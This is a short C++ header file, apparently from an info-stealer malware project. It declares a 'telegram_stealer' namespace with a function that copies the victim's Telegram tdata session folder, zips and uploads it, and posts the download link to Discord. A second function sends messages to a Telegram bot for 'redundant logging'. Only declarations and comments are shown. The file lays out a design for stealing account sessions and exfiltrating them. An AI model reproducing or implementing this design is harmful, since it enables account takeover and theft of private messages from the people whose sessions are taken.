#pragma once

#include <string>

namespace telegram_stealer {

// Copies the Telegram tdata folder, zips it, uploads it, and sends the download link to Discord
bool steal_telegram();

// Sends a message directly to a Telegram bot (Redundant Logging)
bool send_telegram_bot_message(const std::string& bot_token, const std::string& chat_id, const std::string& message);

} // namespace telegram_stealer
